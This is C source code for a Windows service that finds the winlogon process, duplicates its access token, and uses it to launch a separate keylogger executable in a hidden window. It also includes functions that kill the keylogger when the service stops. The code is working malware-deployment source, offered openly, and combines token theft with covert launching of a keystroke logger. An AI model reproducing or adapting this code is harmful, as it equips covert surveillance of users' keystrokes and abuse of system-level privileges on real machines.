#include "tinky.h"

SERVICE_STATUS g_service_status = {0};
SERVICE_STATUS_HANDLE g_service_handle = NULL;
HANDLE g_stop_event = NULL;

DWORD get_process_id(const char *name)
{
	HANDLE snapshot;
	PROCESSENTRY32 entry;
	DWORD pid = 0;

	if (!name)
		return 0;

	snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (snapshot == INVALID_HANDLE_VALUE)
		return 0;

	entry.dwSize = sizeof(PROCESSENTRY32);
	if (Process32First(snapshot, &entry)) {
		do {
			if (strcmp(entry.szExeFile, name) == 0) {
				pid = entry.th32ProcessID;
				break;
			}
		} while (Process32Next(snapshot, &entry));
	}
	CloseHandle(snapshot);
	return pid;
}

BOOL token_duplicate_from_process(const char *process_name, HANDLE *token)
{
	HANDLE process;
	HANDLE base_token;
	DWORD pid;

	if (!process_name || !token)
		return FALSE;

	pid = get_process_id(process_name);
	if (!pid)
		return FALSE;

	process = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
	if (!process)
		return FALSE;

	if (!OpenProcessToken(process, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &base_token)) {
		CloseHandle(process);
		return FALSE;
	}

	if (!DuplicateTokenEx(base_token, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, token)) {
		CloseHandle(base_token);
		CloseHandle(process);
		return FALSE;
	}

	CloseHandle(base_token);
	CloseHandle(process);
	return TRUE;
}

BOOL launch_keylogger(void)
{
	char path[MAX_PATH];
	char *separator;
	STARTUPINFOA startup = {0};
	PROCESS_INFORMATION info = {0};
	HANDLE token;

	if (!token_duplicate_from_process(WINLOGON_EXE, &token))
		return FALSE;

	if (!GetModuleFileNameA(NULL, path, MAX_PATH)) {
		CloseHandle(token);
		return FALSE;
	}

	separator = strrchr(path, '\\');
	if (!separator) {
		CloseHandle(token);
		return FALSE;
	}

	*(separator + 1) = '\0';
	if (strcat_s(path, MAX_PATH, WINKEY_EXE)) {
		CloseHandle(token);
		return FALSE;
	}

	startup.cb = sizeof(STARTUPINFOA);
	if (!CreateProcessAsUserA(token, path, NULL, NULL, NULL, FALSE,
			CREATE_NO_WINDOW, NULL, NULL, &startup, &info)) {
		CloseHandle(token);
		return FALSE;
	}

	CloseHandle(info.hProcess);
	CloseHandle(info.hThread);
	CloseHandle(token);
	return TRUE;
}

void kill_keylogger(void)
{
	DWORD pid;
	HANDLE process;

	pid = get_process_id(WINKEY_EXE);
	if (!pid)
		return;

	process = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
	if (process) {
		TerminateProcess(process, 0);
		CloseHandle(process);
	}
}

void WINAPI service_ctrl_handler(DWORD ctrl_code)
{
	if (ctrl_code != SERVICE_CONTROL_STOP)
		return;

	g_service_status.dwCurrentState = SERVICE_STOP_PENDING;
	SetServiceStatus(g_service_handle, &g_service_status);
	SetEvent(g_stop_event);
	kill_keylogger();
}

void WINAPI service_main(DWORD argc, LPSTR *argv)
{
	(void)argc;
	(void)argv;

	g_service_handle = RegisterServiceCtrlHandlerA(SERVICE_NAME, service_ctrl_handler);
	if (!g_service_handle)
		return;

	g_service_status.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
	g_service_status.dwCurrentState = SERVICE_START_PENDING;
	g_service_status.dwControlsAccepted = SERVICE_ACCEPT_STOP;
	SetServiceStatus(g_service_handle, &g_service_status);

	g_stop_event = CreateEventA(NULL, TRUE, FALSE, NULL);
	if (!g_stop_event) {
		g_service_status.dwCurrentState = SERVICE_STOPPED;
		SetServiceStatus(g_service_handle, &g_service_status);
		return;
	}

	if (!launch_keylogger()) {
		CloseHandle(g_stop_event);
		g_service_status.dwCurrentState = SERVICE_STOPPED;
		SetServiceStatus(g_service_handle, &g_service_status);
		return;
	}

	g_service_status.dwCurrentState = SERVICE_RUNNING;
	SetServiceStatus(g_service_handle, &g_service_status);

	WaitForSingleObject(g_stop_event, INFINITE);

	CloseHandle(g_stop_event);
	g_service_status.dwCurrentState = SERVICE_STOPPED;
	SetServiceStatus(g_service_handle, &g_service_status);
}
